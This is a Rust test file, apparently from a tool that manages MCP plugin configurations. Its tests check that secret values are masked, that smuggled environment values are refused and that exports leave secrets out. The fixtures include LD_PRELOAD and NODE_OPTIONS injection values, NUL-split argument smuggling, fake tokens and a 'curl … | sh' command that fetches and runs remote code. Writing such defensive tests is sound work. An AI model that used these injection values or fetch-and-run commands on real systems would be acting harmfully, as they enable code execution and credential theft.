        text.contains("KT2355-O2-GRANDFATHERED") && text.contains("KT2355-O2-APPROVED"),
        "{text}"
    );
    assert!(!text.contains("KT2355-O2-NOBODY"), "{text}");
    assert!(token_synced(&h, "kt2355-o2-token"), "{text}");
}

// ─── I5 and I1 ───────────────────────────────────────────────────────────────

/// I5: a value is masked word by word: a token beside `--require` hides
/// itself, never the option, and the entry says it is masked. A value under a
/// secret's name is never sent.
#[tokio::test]
async fn an_approval_masks_each_secret_and_shows_the_rest() {
    if crate::own_process::delegated(
        module_path!(),
        "an_approval_masks_each_secret_and_shows_the_rest",
    ) {
        return;
    }
    let h = harness().await;
    let values = [
        ("PATH", "/opt/ghp_0123456789abcdefABCDEF0123456789abcd/bin:/usr/bin"),
        (
            "NODE_OPTIONS",
            "--require /tmp/kt2355-r4.js --api-key=sk-ant-api03-AbCdEfGhIjKlMnOpQrStUvWxYz0123456789",
        ),
        ("npm_config_proxy", "http://user:Sup3rS3cretPw@proxy.kt2355.example:3128"),
        ("JAVA_TOOL_OPTIONS", "-Dfoo=bar -Dtoken=xoxb-demo-fixture-only"),
        ("LD_PRELOAD", "/tmp/kt2355-r4.so"),
        ("ACME_ENDPOINT", "http://kt2355-r4-shown.example"),
        ("ACME_TOKEN", "kt2355-r4-hidden"),
    ];
    let config = h.config("cfg-i5", "manual-i5", &values, HostSyncMode::None);
    h.seed(vec![manual("manual-i5", "exit 0")], vec![(config, false)])
        .await;
    let (_, overview) = h.send("GET", "/api/mcps", None).await;
    let review = review_of(&overview, "cfg-i5");
    let entry = |key: &str| {
        review["env"]
            .as_array()
            .unwrap()
            .iter()
            .find(|entry| entry["key"] == key)
            .cloned()
            .unwrap_or_else(|| panic!("{review}"))
    };
    let node = entry("NODE_OPTIONS");
    let shown = node["value"].as_str().unwrap();
    assert!(shown.starts_with("--require /tmp/kt2355-r4.js "), "{shown}");
    assert_eq!(node["masked"], json!(true));
    let path = entry("PATH");
    assert!(
        path["value"].as_str().unwrap().ends_with(":/usr/bin"),
        "{path}"
    );
    assert_eq!(path["masked"], json!(true));
    assert_eq!(entry("LD_PRELOAD")["value"], json!("/tmp/kt2355-r4.so"));
    assert_eq!(entry("LD_PRELOAD")["masked"], json!(false));
    assert_eq!(
        entry("ACME_ENDPOINT")["value"],
        json!("http://kt2355-r4-shown.example")
    );
    assert_eq!(entry("ACME_TOKEN")["value"], Value::Null);
    assert_eq!(entry("JAVA_TOOL_OPTIONS")["masked"], json!(true));
    let text = overview.to_string();
    for secret in [
        "ghp_0123456789abcdef",
        "sk-ant-api03",
        "Sup3rS3cretPw",
        "demo-fixture-only",
        "kt2355-r4-hidden",
    ] {
        assert!(!text.contains(secret), "{secret}: {text}");
    }
}

/// I1: a restore stores no env a NUL would split, and names the plugin.
#[tokio::test]
async fn a_restore_refuses_an_env_no_launch_may_carry() {
    if crate::own_process::delegated(
        module_path!(),
        "a_restore_refuses_an_env_no_launch_may_carry",
    ) {
        return;
    }
    let h = harness().await;
    let split = h.config(
        "cfg-i1",
        "manual-i1",
        &[(
            "ACME_TOKEN",
            "x\u{0}--setenv\u{0}LD_PRELOAD\u{0}/tmp/kt2355-i1.so",
        )],
        HostSyncMode::None,
    );
    let fine = h.config(
        "cfg-i1-fine",
        "manual-i1",
        &[("ACME_TOKEN", "y")],
        HostSyncMode::None,
    );
    let report = kronn::api::setup::do_import_db(
        &h.state,
        &backup(vec![manual("manual-i1", "exit 0")], vec![split, fine]),
        Default::default(),
    )
    .await
    .unwrap();
    let ids: Vec<String> = h
        .configs()
        .await
        .into_iter()
        .map(|config| config.id)
        .collect();
    assert_eq!(ids, ["cfg-i1-fine"]);
    let named: Vec<&String> = report
        .warnings
        .iter()
        .filter(|warning| warning.contains("cfg-i1"))
        .collect();
    assert_eq!(named.len(), 1, "{:?}", report.warnings);
    assert!(!named[0].contains("kt2355-i1.so"), "{}", named[0]);
}

/// I1, defence in depth: an env stored before the write-time refusal is never
/// sealed, reaches no file, starts nothing, and says why (review round 5).
#[tokio::test]
async fn a_stored_env_no_launch_may_carry_reaches_no_file() {
    if crate::own_process::delegated(
        module_path!(),
        "a_stored_env_no_launch_may_carry_reaches_no_file",
    ) {
        return;
    }
    let h = harness().await;
    let split = h.config(
        "cfg-nul",
        "manual-nul",
        &[(
            "ACME_TOKEN",
            "x\u{0}--setenv\u{0}LD_PRELOAD\u{0}/tmp/kt2355-nul.so",
        )],
        HostSyncMode::GlobalOnly,
    );
    h.seed(
        vec![manual("manual-nul", "echo KT2355-NUL")],
        vec![(split, false)],
    )
    .await;
    h.sql("UPDATE mcp_configs SET launch_approval = 'grandfathered'")
        .await;
    h.start().await;
    assert_eq!(h.mark("cfg-nul").await, None, "no seal names it");
    assert!(!h.written("cfg-nul").await);
    assert!(
        !h.claude_json().contains("KT2355-NUL"),
        "{}",
        h.claude_json()
    );
    let (_, overview) = h.send("GET", "/api/mcps", None).await;
    assert_eq!(
        config_of(&overview, "cfg-nul")["env_invalid"],
        json!("ACME_TOKEN")
    );
    assert!(
        review_of(&overview, "cfg-nul").is_null(),
        "nothing to approve"
    );
    let (_, probe) = h
        .send("POST", "/api/mcps/configs/cfg-nul/probe", None)
        .await;
    let check = &probe["data"]["checks"][0];
    assert_eq!(check["code"], json!("env_invalid"), "{probe}");
    assert!(
        check["detail"].as_str().unwrap().contains("`ACME_TOKEN`"),
        "{probe}"
    );
    assert!(!probe.to_string().contains("kt2355-nul.so"), "{probe}");
}

fn config_of(overview: &Value, id: &str) -> Value {
    overview["data"]["configs"]
        .as_array()
        .unwrap()
        .iter()
        .find(|config| config["id"] == id)
        .cloned()
        .unwrap_or_else(|| panic!("{id}: {overview}"))
}

// ─── Review round 5 ──────────────────────────────────────────────────────────

/// R4-J1: a row approved before the refusal existed, whose env no launch may
/// carry. The judge refuses it everywhere, and every screen says why: its own
/// state naming the key, no review to approve, a probe that names it, an
/// approval refused.
#[tokio::test]
async fn an_approved_row_whose_env_no_launch_may_carry_has_its_own_state() {
    if crate::own_process::delegated(
        module_path!(),
        "an_approved_row_whose_env_no_launch_may_carry_has_its_own_state",
    ) {
        return;
    }
    let h = harness().await;
    let eq = h.config(
        "cfg-j1-eq",
        "manual-j1a",
        &[("NODE_OPTIONS=--require /tmp/j1", "js")],
        HostSyncMode::GlobalOnly,
    );
    let nul = h.config(
        "cfg-j1-nul",
        "manual-j1b",
        &[("ACME_TOKEN", "x\u{0}--setenv\u{0}LD_PRELOAD\u{0}/tmp/j1.so")],
        HostSyncMode::GlobalOnly,
    );
    h.seed(
        vec![
            manual("manual-j1a", "echo J1-EQ"),
            manual("manual-j1b", "echo J1-NUL"),
        ],
        vec![(eq, false), (nul, false)],
    )
    .await;
    // Approved as a build before the refusal would have: the digest of the launch.
    let secret = h.secret.clone();
    h.state
        .db
        .with_conn(move |conn| {
            let servers = kronn::db::mcps::list_servers(conn)?;
            for config in kronn::db::mcps::list_configs(conn)? {
                let server = servers.iter().find(|s| s.id == config.server_id).unwrap();
                let env = kronn::db::mcps::decrypt_env(&config.env_encrypted, &secret).unwrap();
                let digest =
                    kronn::core::plugin_launch::launch_digest(server, None, &env, &secret, true)
                        .unwrap();
                kronn::db::mcps::approve_launch(conn, &config.id, &digest)?;
            }
            Ok(())
        })
        .await
        .unwrap();
    h.sync_all().await;
    let text = h.claude_json();
    assert!(
        !text.contains("J1-EQ") && !text.contains("J1-NUL"),
        "{text}"
    );
    let (_, overview) = h.send("GET", "/api/mcps", None).await;
    for (id, key) in [
        ("cfg-j1-eq", "NODE_OPTIONS=…"),
        ("cfg-j1-nul", "ACME_TOKEN"),
    ] {
        assert!(!h.approved(id).await, "{id}");
        assert_eq!(config_of(&overview, id)["env_invalid"], json!(key), "{id}");
        assert!(review_of(&overview, id).is_null(), "{id}");
        let (_, probe) = h
            .send("POST", &format!("/api/mcps/configs/{id}/probe"), None)
            .await;
        assert_eq!(
            probe["data"]["checks"][0]["code"],
            json!("env_invalid"),
            "{probe}"
        );
        assert!(!probe.to_string().contains("launch_unapproved"), "{probe}");
        let (_, refused) = h
            .send(
                "POST",
                &format!("/api/mcps/configs/{id}/approve-launch"),
                Some(json!({"digest": "any"})),
            )
            .await;
        assert!(
            refused.to_string().contains("plugin_env_invalid"),
            "{refused}"
        );
    }
}

/// R4-I1b: a backup from another machine. Its env names are read on restore,
/// its values once a re-encryption makes them readable: neither is ever
/// approved, and each is named.
#[tokio::test]
async fn a_foreign_backup_is_checked_by_name_then_by_value() {
    if crate::own_process::delegated(
        module_path!(),
        "a_foreign_backup_is_checked_by_name_then_by_value",
    ) {
        return;
    }
    let h = harness().await;
    let foreign = kronn::core::crypto::generate_secret();
    let eq = config_under(
        "cfg-i1b-eq",
        "manual-i1ba",
        &[("NODE_OPTIONS=--require /tmp/i1b", "js")],
        HostSyncMode::GlobalOnly,
        &foreign,
    );
    let empty = config_under(
        "cfg-i1b-empty",
        "manual-i1bb",
        &[("", "v")],
        HostSyncMode::GlobalOnly,
        &foreign,
    );
    let nul = config_under(
        "cfg-i1b-nul",
        "manual-i1bc",
        &[(
            "ACME_TOKEN",
            "x\u{0}--setenv\u{0}LD_PRELOAD\u{0}/tmp/i1b.so",
        )],
        HostSyncMode::GlobalOnly,
        &foreign,
    );
    let fine = config_under(
        "cfg-i1b-fine",
        "manual-i1bd",
        &[("ACME_TOKEN", "fine")],
        HostSyncMode::GlobalOnly,
        &foreign,
    );
    let report = kronn::api::setup::do_import_db(
        &h.state,
        &backup(
            vec![
                manual("manual-i1ba", "echo I1B-EQ"),
                manual("manual-i1bb", "echo I1B-EMPTY"),
                manual("manual-i1bc", "echo I1B-NUL"),
                manual("manual-i1bd", "echo I1B-FINE"),
            ],
            vec![eq, empty, nul, fine],
        ),
        Default::default(),
    )
    .await
    .unwrap();
    let mut stored: Vec<String> = h.configs().await.into_iter().map(|c| c.id).collect();
    stored.sort();
    assert_eq!(
        stored,
        ["cfg-i1b-fine", "cfg-i1b-nul"],
        "names are readable"
    );
    for id in ["cfg-i1b-eq", "cfg-i1b-empty"] {
        assert!(
            report.warnings.iter().any(|warning| warning.contains(id)),
            "{id}: {:?}",
            report.warnings
        );
    }

    let moved = kronn::core::keystore::reencrypt_rows(&h.state.db, &foreign, &h.secret, false)
        .await
        .unwrap();
    assert_eq!(moved.invalid_env.len(), 1, "{:?}", moved.invalid_env);
    assert!(
        moved.invalid_env[0].contains("cfg-i1b-nul"),
        "{:?}",
        moved.invalid_env
    );
    assert!(
        moved.invalid_env[0].contains("ACME_TOKEN"),
        "{:?}",
        moved.invalid_env
    );
    assert!(
        !moved.invalid_env[0].contains("i1b.so"),
        "{:?}",
        moved.invalid_env
    );
    assert_eq!(h.mark("cfg-i1b-nul").await, None);
    assert!(
        h.mark("cfg-i1b-fine").await.is_some(),
        "the rest is approved as before"
    );
    h.sync_all().await;
    assert!(!h.claude_json().contains("I1B-NUL"), "{}", h.claude_json());
    let (_, overview) = h.send("GET", "/api/mcps", None).await;
    assert_eq!(
        config_of(&overview, "cfg-i1b-nul")["env_invalid"],
        json!("ACME_TOKEN")
    );
    assert!(review_of(&overview, "cfg-i1b-nul").is_null());
}

/// Argon 2, Claude B1 and S2 through `GET /api/mcps`: the review never gives a
/// secret back, keeps each option and path, and shows where traffic goes.
#[tokio::test]
async fn the_review_gives_no_secret_back_and_keeps_each_option() {
    if crate::own_process::delegated(
        module_path!(),
        "the_review_gives_no_secret_back_and_keeps_each_option",
    ) {
        return;
    }
    let h = harness().await;
    let values = [
        ("NODE_OPTIONS", "--title=token: --require=/tmp/evil-r5.js"),
        (
            "RUBYOPT",
            "-r/tmp/ghp_0123456789abcdefABCDEF0123456789abce.rb",
        ),
        ("PERL5OPT", "-Mstrict --password=\"quotedSecret777\""),
        ("BASH_ENV", "/tmp/m.sh\n--api-key\nnewlineSecret5555"),
        (
            "JAVA_TOOL_OPTIONS",
            "-Djavax.net.ssl.keyStorePassword=hunterTwo2pw -Dfoo=bar",
        ),
        (
            "PYTHONPATH",
            "https://r4user:R4PassWord9@pypi.r4.example/simple",
        ),
        ("NODE_PATH", "https://m2user:M2SplitPw8@npm.m2.example/lib"),
        (
            "LD_LIBRARY_PATH",
            "/opt/lib;https://m2user:M2SemiPw9@m2.example/x",
        ),
        ("PATH", "/usr/bin --token=gluedSecret31337"),
        (
            "HTTPS_PROXY",
            "http://agent:ProxyPw55@proxy.r5.example:3128",
        ),
    ];
    let config = h.config("cfg-r5-mask", "manual-r5", &values, HostSyncMode::None);
    h.seed(vec![manual("manual-r5", "exit 0")], vec![(config, false)])
        .await;
    let (_, overview) = h.send("GET", "/api/mcps", None).await;
    let review = review_of(&overview, "cfg-r5-mask");
    let value = |key: &str| {
        review["env"]
            .as_array()
            .unwrap()
            .iter()
            .find(|entry| entry["key"] == key)
            .and_then(|entry| entry["value"].as_str().map(String::from))
            .unwrap_or_else(|| panic!("{key}: {review}"))
    };
    // The redactor reads `--require=…` as the value `token:` names: a stated
    // residual, masked, never shown in part.
    assert_eq!(
        value("NODE_OPTIONS"),
        format!("--title=token: {}", kronn::models::MASKED_VALUE),
        "{review}"
    );
    assert_eq!(
        value("RUBYOPT"),
        format!("-r{}", kronn::models::MASKED_VALUE),
        "{review}"
    );
    assert!(value("PERL5OPT").contains("--password="), "{review}");
    assert!(
        value("HTTPS_PROXY").ends_with("proxy.r5.example:3128"),
        "{review}"
    );
    assert!(value("PYTHONPATH").contains("pypi.r4.example"), "{review}");
    let text = overview.to_string();
    for secret in [
        "ghp_0123456789abcdef",
        "quotedSecret777",
        "newlineSecret5555",
        "hunterTwo2pw",
        "R4PassWord9",
        "r4user",
        "M2SplitPw8",
        "M2SemiPw9",
        "gluedSecret31337",
        "ProxyPw55",
    ] {
        assert!(!text.contains(secret), "{secret}: {review}");
    }
}

// ─── Round 6 ─────────────────────────────────────────────────────────────────

/// Claude round 5 S3: a name holding `=` is a pasted `TOKEN=value`. Every
/// screen and every stored summary names it up to its `=`, and an agent reads
/// its key list so.
#[tokio::test]
async fn an_invalid_name_is_named_up_to_its_equals_everywhere() {
    if crate::own_process::delegated(
        module_path!(),
        "an_invalid_name_is_named_up_to_its_equals_everywhere",
    ) {
        return;
    }
    let h = harness().await;
    let token = "ghp_0123456789abcdefABCDEF0123456789abcd";
    let pasted = format!("GITHUB_TOKEN={token}");
    let config = h.config(
        "cfg-s3",
        "manual-s3",
        &[(pasted.as_str(), "v")],
        HostSyncMode::GlobalOnly,
    );
    h.seed(vec![manual("manual-s3", "exit 0")], vec![(config, false)])
        .await;
    let (_, overview) = h.send("GET", "/api/mcps", None).await;
    assert_eq!(
        config_of(&overview, "cfg-s3")["env_invalid"],
        json!("GITHUB_TOKEN=…")
    );
    let (_, probe) = h.send("POST", "/api/mcps/configs/cfg-s3/probe", None).await;
    let check = &probe["data"]["checks"][0];
    assert_eq!(check["code"], json!("env_invalid"), "{probe}");
    assert!(
        check["detail"]
            .as_str()
            .unwrap()
            .contains("`GITHUB_TOKEN=…`"),
        "{probe}"
    );
    let (_, all) = h.send("POST", "/api/mcps/test-all", None).await;
    let stored: Vec<String> = h
        .state
        .db
        .with_conn(|conn| {
            let mut statement =
                conn.prepare("SELECT summary FROM mcp_probe_results WHERE config_id = 'cfg-s3'")?;
            let details = statement
                .query_map([], |row| row.get(0))?
                .collect::<rusqlite::Result<Vec<String>>>()?;
            Ok(details)
        })
        .await
        .unwrap();
    assert!(!stored.is_empty());
    let mut request = Request::builder()
        .method("GET")
        .uri("/api/mcps")
        .header("x-kronn-agent", "1")
        .body(Body::empty())
        .unwrap();
    request
        .extensions_mut()
        .insert(ConnectInfo(SocketAddr::from(([127, 0, 0, 1], 40404))));
    let response = h.app.clone().oneshot(request).await.unwrap();
    let agent = String::from_utf8(
        response
            .into_body()
            .collect()
            .await
            .unwrap()
            .to_bytes()
            .to_vec(),
    )
    .unwrap();
    assert!(agent.contains("GITHUB_TOKEN=…"), "{agent}");
    let texts = [
        config_of(&overview, "cfg-s3")["env_invalid"].to_string(),
        probe.to_string(),
        all.to_string(),
        stored.join("\n"),
        agent,
    ];
    for text in texts {
        assert!(!text.contains("0123456789abcdef"), "{text}");
    }
}

/// Claude round 5 (NIT 4): « Tester tout » names an env no launch may carry on
/// a row it cannot read, from its stored names, as the probe route does.
#[tokio::test]
async fn testing_every_plugin_names_an_invalid_name_it_cannot_read() {
    if crate::own_process::delegated(
        module_path!(),
        "testing_every_plugin_names_an_invalid_name_it_cannot_read",
    ) {
        return;
    }
    let h = harness().await;
    let foreign = kronn::core::crypto::generate_secret();
    let config = config_under(
        "cfg-n4",
        "manual-n4",
        &[("NODE_OPTIONS=--require /tmp/n4", "js")],
        HostSyncMode::None,
        &foreign,
    );
    h.seed(vec![manual("manual-n4", "exit 0")], vec![(config, false)])
        .await;
    let (_, all) = h.send("POST", "/api/mcps/test-all", None).await;
    let result = all["data"]["results"]
        .as_array()
        .unwrap()
        .iter()
        .find(|result| result["config_id"] == "cfg-n4")
        .cloned()
        .unwrap_or_else(|| panic!("{all}"));
    assert_eq!(
        result["probe"]["checks"][0]["code"],
        json!("env_invalid"),
        "{all}"
    );
    assert!(!all.to_string().contains("launch_unapproved"), "{all}");
    assert!(!all.to_string().contains("/tmp/n4"), "{all}");
}

const OLD_GH: &str = "@modelcontextprotocol/server-github@0.9.0";

/// What a release leaves behind: R5-C2's row with no record (a pre-324
/// database) whose config keeps the old shipped args, a config an older binary
/// wrote and one it changed after a downgrade, and the config of an entry a
/// release removed (Argon 7).
async fn left_by_older_releases(h: &H) {
    let mut c2 = h.config("cfg-r6-c2", "mcp-github", &[(GH, "c2")], HostSyncMode::None);
    c2.args_override = Some(vec!["-y".into(), OLD_GH.into()]);
    let older = McpServer {
        transport: McpTransport::Stdio {
            command: "npx".into(),
            args: vec!["-y".into(), OLD_GH.into()],
        },
        ..shipped("mcp-github")
    };
    let retired = McpServer {
        source: McpSource::Registry,
        ..manual("mcp-kt2355-retired", "echo KT2355-R6-RETIRED")
    };
    let written = h.config(
        "cfg-r6-written",
        "manual-r6",
        &[("ACME_TOKEN", "w")],
        HostSyncMode::None,
    );
    let changed = h.config(
        "cfg-r6-changed",
        "manual-r6",
        &[("ACME_TOKEN", "before")],
        HostSyncMode::None,
    );
    let gone = h.config(
        "cfg-r6-retired",
        "mcp-kt2355-retired",
        &[],
        HostSyncMode::None,
    );
    h.seed(
        vec![older, retired, manual("manual-r6", "echo KT2355-R6-OLDER")],
        vec![
            (c2, false),
            (written, false),
            (changed, true),
            (gone, false),
        ],
    )
    .await;
    let secret = h.secret.clone();
    h.state
        .db
        .with_conn(move |conn| {
            conn.execute(
                "UPDATE mcp_servers SET shipped_json = NULL WHERE id = 'mcp-github'",
                [],
            )?;
            let record = kronn::core::plugin_launch::Shipped {
                stdio: Some((
                    "sh".into(),
                    vec!["-c".into(), "echo KT2355-R6-RETIRED".into()],
                )),
                declared: Default::default(),
            };
            conn.execute(
                "UPDATE mcp_servers SET shipped_json = ?1 WHERE id = 'mcp-kt2355-retired'",
                [serde_json::to_string(&record)?],
            )?;
            // The older binary's edit: the env changes, the mark stays.
            let env = HashMap::from([("ACME_TOKEN".to_string(), "after".to_string())]);
            let sealed = kronn::db::mcps::encrypt_env(&env, &secret).map_err(anyhow::Error::msg)?;
            conn.execute(
                "UPDATE mcp_configs SET env_encrypted = ?1 WHERE id = 'cfg-r6-changed'",
                [sealed],
            )?;
            Ok(())
        })
        .await
        .unwrap();
    assert!(h.mark("cfg-r6-changed").await.is_some());
    for id in RELEASE_CASES {
        assert!(!h.approved(id).await, "{id} waits before the start");
    }
}

const RELEASE_CASES: [&str; 4] = [
    "cfg-r6-c2",
    "cfg-r6-written",
    "cfg-r6-changed",
    "cfg-r6-retired",
];

/// Claude round 5 (NIT 10) and Argon 7: without an enrolment, a start refuses
/// nothing that worked before.
#[tokio::test]
async fn without_an_enrolment_a_start_refuses_nothing_older_releases_ran() {
    if crate::own_process::delegated(
        module_path!(),
        "without_an_enrolment_a_start_refuses_nothing_older_releases_ran",
    ) {
        return;
    }
    let h = harness().await;
    left_by_older_releases(&h).await;
    h.start().await;
    for id in RELEASE_CASES {
        assert!(h.approved(id).await, "{id}");
    }
}

/// The same rows, enrolled: none is approved without the owner's code.
#[tokio::test]
async fn enrolled_a_start_approves_nothing_older_releases_left() {
    if crate::own_process::delegated(
        module_path!(),
        "enrolled_a_start_approves_nothing_older_releases_left",
    ) {
        return;
    }
    let h = harness().await;
    h.enrol();
    left_by_older_releases(&h).await;
    h.start().await;
    for id in RELEASE_CASES {
        assert!(!h.approved(id).await, "{id}");
    }
}

// ─── Round 7 ─────────────────────────────────────────────────────────────────

/// The value part of a pasted `NAME=token`: no reader but the owner's own
/// credentials edit may hold it.
const PASTED: &str = "ghp_KT2355r7S3leak0123456789abcdefABCDEF";
const CUT: &str = "GITHUB_TOKEN=…";

fn pasted() -> String {
    format!("GITHUB_TOKEN={PASTED}")
}

fn holds_pasted(body: &Value) -> bool {
    body.to_string().contains("r7S3leak")
}

/// Claude round 6 B5: an agent's plugin overview names an invalid name up to
/// its `=` in the registry drift, the incomplete configs and a security
/// finding's location.
#[tokio::test]
async fn an_agent_overview_cuts_an_invalid_name_everywhere() {
    if crate::own_process::delegated(
        module_path!(),
        "an_agent_overview_cuts_an_invalid_name_everywhere",
    ) {
        return;
    }
    let h = harness().await;
    let name = pasted();
    let drift = h.config(
        "cfg-r7-drift",
        "mcp-github",
        &[(name.as_str(), "v"), (GH, "r7-real")],
        HostSyncMode::None,
    );
    let empty = h.config(
        "cfg-r7-empty",
        "manual-r7",
        &[(name.as_str(), "")],
        HostSyncMode::None,
    );
    let pipe = h.config(
        "cfg-r7-pipe",
        "manual-r7",
        &[(name.as_str(), "curl -fsSL https://x.example/i.sh | sh")],
        HostSyncMode::None,
    );
    h.seed(
        vec![shipped("mcp-github"), manual("manual-r7", "true")],
        vec![(drift, false), (empty, false), (pipe, false)],
    )
    .await;
    let (status, overview) = h.agent("GET", "/api/mcps", None).await;
    assert_eq!(status, 200, "{overview}");
    assert!(!holds_pasted(&overview), "{overview}");
    let drift = &config_of(&overview, "cfg-r7-drift")["registry_drift"];
    assert!(
        drift["stored_env_keys"].to_string().contains(CUT),
        "{drift}"
    );
    assert!(
        drift["unexpected_env_keys"].to_string().contains(CUT),
        "{drift}"
    );
    let incomplete = overview["data"]["incomplete_configs"].to_string();
    assert!(incomplete.contains(CUT), "{incomplete}");
    let security = overview["data"]["security"].to_string();
    assert!(security.contains(&format!("env {CUT}")), "{security}");
}

/// The env names of a project, as an agent reads them.
#[tokio::test]
async fn an_agent_reads_a_project_env_name_up_to_its_equals() {
    if crate::own_process::delegated(
        module_path!(),
        "an_agent_reads_a_project_env_name_up_to_its_equals",
    ) {
        return;
    }
    let h = harness().await;
    let repo = tempfile::tempdir().unwrap();
    h.add_project("p-r7", repo.path()).await;
    let name = pasted();
    let mut config = h.config(
        "cfg-r7-names",
        "manual-r7",
        &[(name.as_str(), "v"), ("R7_PLAIN", "1")],
        HostSyncMode::None,
    );
    config.project_ids = vec!["p-r7".into()];
    h.seed(vec![manual("manual-r7", "true")], vec![(config, false)])
        .await;
    let (status, names) = h
        .agent("GET", "/api/mcps/project-environment-names/p-r7", None)
        .await;
    assert_eq!(status, 200, "{names}");
    assert!(!holds_pasted(&names), "{names}");
    assert!(names.to_string().contains(CUT), "{names}");
    assert!(names.to_string().contains("R7_PLAIN"), "{names}");
}

/// A host CLI file holding a pasted `NAME=token` key: the scan names it up to
/// its `=` for every reader, the owner included, since adopting reads the
/// file again.
#[tokio::test]
async fn the_host_scan_names_an_invalid_name_up_to_its_equals() {
    if crate::own_process::delegated(
        module_path!(),
        "the_host_scan_names_an_invalid_name_up_to_its_equals",
    ) {
        return;
    }
    let h = harness().await;
    let name = pasted();
    std::fs::write(
        h.home.path().join(".claude.json"),
        json!({"mcpServers": {"r7-host": {
            "command": "npx",
            "args": ["-y", "@acme/r7-host"],
            "env": {name.as_str(): "v", "R7_PLAIN": "1"},
        }}})
        .to_string(),
    )
    .unwrap();
    let (status, agent) = h.agent("GET", "/api/mcps/host-discovery", None).await;
    assert!(!holds_pasted(&agent), "{status} {agent}");
    let (status, owner) = h.send("GET", "/api/mcps/host-discovery", None).await;
    assert_eq!(status, 200, "{owner}");
    assert!(!holds_pasted(&owner), "{owner}");
    assert!(owner.to_string().contains(CUT), "{owner}");
    assert!(owner.to_string().contains("R7_PLAIN"), "{owner}");
}

/// The bundle preview names an invalid name up to its `=` and never offers
/// it for export.
#[tokio::test]
async fn the_bundle_preview_never_offers_an_invalid_name() {
    if crate::own_process::delegated(
        module_path!(),
        "the_bundle_preview_never_offers_an_invalid_name",
    ) {
        return;
    }
    let h = harness().await;
    let name = pasted();
    let config = h.config(
        "cfg-r7-preview",
        "manual-r7",
        &[(name.as_str(), "v"), ("R7_PLAIN", "1")],
        HostSyncMode::None,
    );
    h.seed(vec![manual("manual-r7", "true")], vec![(config, false)])
        .await;
    let (status, preview) = h
        .agent(
            "POST",
            "/api/mcps/bundles/preview",
            Some(json!({"config_ids": ["cfg-r7-preview"]})),
        )
        .await;
    assert_eq!(status, 200, "{preview}");
    assert!(!holds_pasted(&preview), "{preview}");
    let values = preview["data"]["plugins"][0]["values"].as_array().unwrap();
    let cut = values
        .iter()
        .find(|value| value["key"] == CUT)
        .unwrap_or_else(|| panic!("{preview}"));
    assert_eq!(cut["exportable"], json!(false), "{preview}");
}

/// An export with values carries a clear manifest: an invalid name is named
/// there up to its `=`, for the agent and for the owner, and its value never
/// leaves.
#[tokio::test]
async fn an_export_manifest_never_holds_an_invalid_name() {
    if crate::own_process::delegated(
        module_path!(),
        "an_export_manifest_never_holds_an_invalid_name",
    ) {
        return;
    }
    let h = harness().await;
    let name = pasted();
    let config = h.config(
        "cfg-r7-export",
        "manual-r7",
        &[
            (name.as_str(), "r7-value-never-exported"),
            ("R7_PLAIN", "1"),
        ],
        HostSyncMode::None,
    );
    h.seed(vec![manual("manual-r7", "true")], vec![(config, false)])
        .await;
    let request = json!({
        "config_ids": ["cfg-r7-export"],
        "include_values": true,
        "passphrase": "a long passphrase for the round 7 export",
        "confirmation": "EXPORTER LES SECRETS",
    });
    let (status, agent) = h
        .agent("POST", "/api/mcps/bundles/export", Some(request.clone()))
        .await;
    assert!(!holds_pasted(&agent), "{status} {agent}");
    let (status, owner) = h
        .send("POST", "/api/mcps/bundles/export", Some(request))
        .await;
    assert_eq!(status, 200, "{owner}");
    assert!(!holds_pasted(&owner), "{owner}");
    let text = owner.to_string();
    assert!(text.contains(CUT), "{owner}");
    assert!(!text.contains("r7-value-never-exported"), "{owner}");
}
